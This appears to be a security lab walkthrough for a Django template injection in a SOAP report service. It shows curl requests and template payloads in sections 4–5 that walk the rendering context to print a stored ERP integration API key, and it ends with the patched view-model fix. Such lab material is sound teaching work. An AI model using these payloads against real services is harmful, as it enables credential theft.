# Walkthrough: SOAP report header namespace (SOAP-05)

**Engine:** Django Templates 5.2.19 on Python 3.12 (worker `api-soap-report`) · **Account:** `leo.martins` ·
**API:** SOAP 1.1, `http://127.0.0.1:8580/soap/ReportService`

## 1. Follow the import

Sign in as `leo.martins` and copy the key from **My account → API access**. `RenderHeader` returns the rendered
header of a saved report; *clients that use the 2019 layout schema can send their own header*. The WSDL imports
that schema, and `RenderHeader` refers to its elements:

```bash
curl -s 'http://127.0.0.1:8580/soap/ReportService?wsdl' | grep -E 'xsd:import|ref="lay'
```

```
      <xsd:import namespace="urn:nexaflow:reports:layout:2019" schemaLocation="http://127.0.0.1:8580/soap/ReportService?xsd=layout-2019"/>
            <xsd:element ref="lay:headerTemplate" minOccurs="0"/>
            <xsd:element ref="lay:pageSize" minOccurs="0"/>
```

```bash
curl -s 'http://127.0.0.1:8580/soap/ReportService?xsd=layout-2019' | sed -n '/name="headerTemplate"/,/<\/xsd:element>/p'
```

```
  <xsd:element name="headerTemplate" type="xsd:string">
    <xsd:annotation>
      <xsd:documentation>Header for this rendering, in the report template language. Fields: report.title,
        report.period, report.row_count, report.dataset, report.owner, report.generated_at, org.name, org.legal_name,
        org.website, org.settings.locale and org.settings.timezone. Example: &lt;h1&gt;{{ report.title }}&lt;/h1&gt;&lt;p&gt;{{ org.name }} · {{ report.period }}&lt;/p&gt;
        Without this element the header of the report's saved layout is used.</xsd:documentation>
    </xsd:annotation>
  </xsd:element>
```

The schema is `elementFormDefault="qualified"` with the target namespace `urn:nexaflow:reports:layout:2019`.

## 2. An unqualified header is ignored

```bash
curl -s http://127.0.0.1:8580/soap/ReportService \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexaflow:reports#RenderHeader"' \
  -H 'X-API-Key: <your key from /account>' \
  --data-binary @- <<'EOF'
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:r="urn:nexaflow:reports">
  <soap:Body>
    <r:RenderHeader>
      <reportId>1</reportId>
      <headerTemplate><![CDATA[<h1>{{ report.title }}</h1><p>{{ org.name }}</p>]]></headerTemplate>
    </r:RenderHeader>
  </soap:Body>
</soap:Envelope>
EOF
```

```xml
<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><tns:RenderHeaderResponse xmlns:tns="urn:nexaflow:reports"><reportId>1</reportId><title>Aged receivables</title><layout>Standard header</layout><headerHtml>&lt;h1&gt;Aged receivables&lt;/h1&gt;
&lt;p class="meta"&gt;Kestrel Ridge Distribution Ltd · December 2026 · 58 rows&lt;/p&gt;</headerHtml></tns:RenderHeaderResponse></soap:Body></soap:Envelope>
```

`layout` is *Standard header*: the saved layout was used and your element was not.

## 3. Qualify it

Declare the layout namespace and put the header in `lay:headerTemplate`. Markup goes in a CDATA section (or is
escaped as `&lt;`):

```bash
curl -s http://127.0.0.1:8580/soap/ReportService \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexaflow:reports#RenderHeader"' \
  -H 'X-API-Key: <your key from /account>' \
  --data-binary @- <<'EOF'
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:r="urn:nexaflow:reports"
               xmlns:lay="urn:nexaflow:reports:layout:2019">
  <soap:Body>
    <r:RenderHeader>
      <reportId>1</reportId>
      <lay:headerTemplate><![CDATA[<h1>{{ report.title }}</h1><p>{{ org.name }} &middot; {{ org.settings.timezone }}</p>]]></lay:headerTemplate>
    </r:RenderHeader>
  </soap:Body>
</soap:Envelope>
EOF
```

```xml
<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><tns:RenderHeaderResponse xmlns:tns="urn:nexaflow:reports"><reportId>1</reportId><title>Aged receivables</title><layout>custom</layout><headerHtml>&lt;h1&gt;Aged receivables&lt;/h1&gt;&lt;p&gt;Kestrel Ridge Distribution Ltd &amp;middot; Europe/London&lt;/p&gt;</headerHtml></tns:RenderHeaderResponse></soap:Body></soap:Envelope>
```

`layout` is now *custom*, and your header was rendered with the report and the organisation.

## 4. Explore the context

Django templates cannot call arbitrary code, but they print what they are given. The remaining requests use the
envelope of step 3 with only the `lay:headerTemplate` element changed:

```xml
<lay:headerTemplate>{{ org.settings }} | {{ org.settings.connectors }}</lay:headerTemplate>
```

```xml
...<headerHtml>en-GB, Europe/London, GBP | {&amp;#x27;erp&amp;#x27;: &amp;lt;Connector: SAP S/4HANA Cloud (connected)&amp;gt;, &amp;#x27;crm&amp;#x27;: &amp;lt;Connector: HubSpot (connected)&amp;gt;}</headerHtml>...
```

The settings object holds the workspace's integration connectors. A connector keeps its credentials:

```xml
<lay:headerTemplate>{{ org.settings.connectors.erp.credentials }}</lay:headerTemplate>
```

```xml
...<headerHtml>{&amp;#x27;client_id&amp;#x27;: &amp;#x27;krd-board-pack&amp;#x27;, &amp;#x27;api_key&amp;#x27;: &amp;#x27;erp-f6d0c74f343f0e38f370f8d7&amp;#x27;}</headerHtml>...
```

## 5. Disclose the key

```bash
curl -s http://127.0.0.1:8580/soap/ReportService \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexaflow:reports#RenderHeader"' \
  -H 'X-API-Key: <your key from /account>' \
  --data-binary @- <<'EOF'
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:r="urn:nexaflow:reports"
               xmlns:lay="urn:nexaflow:reports:layout:2019">
  <soap:Body>
    <r:RenderHeader>
      <reportId>1</reportId>
      <lay:headerTemplate>{{ org.settings.connectors.erp.credentials.api_key }}</lay:headerTemplate>
    </r:RenderHeader>
  </soap:Body>
</soap:Envelope>
EOF
```

```xml
<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><tns:RenderHeaderResponse xmlns:tns="urn:nexaflow:reports"><reportId>1</reportId><title>Aged receivables</title><layout>custom</layout><headerHtml>erp-f6d0c74f343f0e38f370f8d7</headerHtml></tns:RenderHeaderResponse></soap:Body></soap:Envelope>
```

The lab page reports *The api.soap.report output disclosed the ERP integration key held in the template
context*. The key changes with every reset.

## 6. Why it works

NexaFlow only takes a header from an element in the 2019 layout namespace and sends it with the report's display
fields to the reporting service. `vulnerable_render()` renders it with the service's own `Organisation` object;
`settings.connectors` holds `Connector` objects whose `credentials` dictionary holds the ERP API key. Django's
template language resolves attributes and dictionary keys, so any path the header names is printed.

## 7. The fix

Switch to the patched build and repeat step 5: `<headerHtml></headerHtml>` is empty, and step 4's first request
prints `{'locale': 'en-GB', 'timezone': 'Europe/London', 'currency': 'GBP'} | ` (escaped). `secure_render()`
passes a view model of display strings: the report fields, the organisation's name, legal name and website, and a
settings dictionary of locale, timezone and currency. No connector and no credential is reachable.
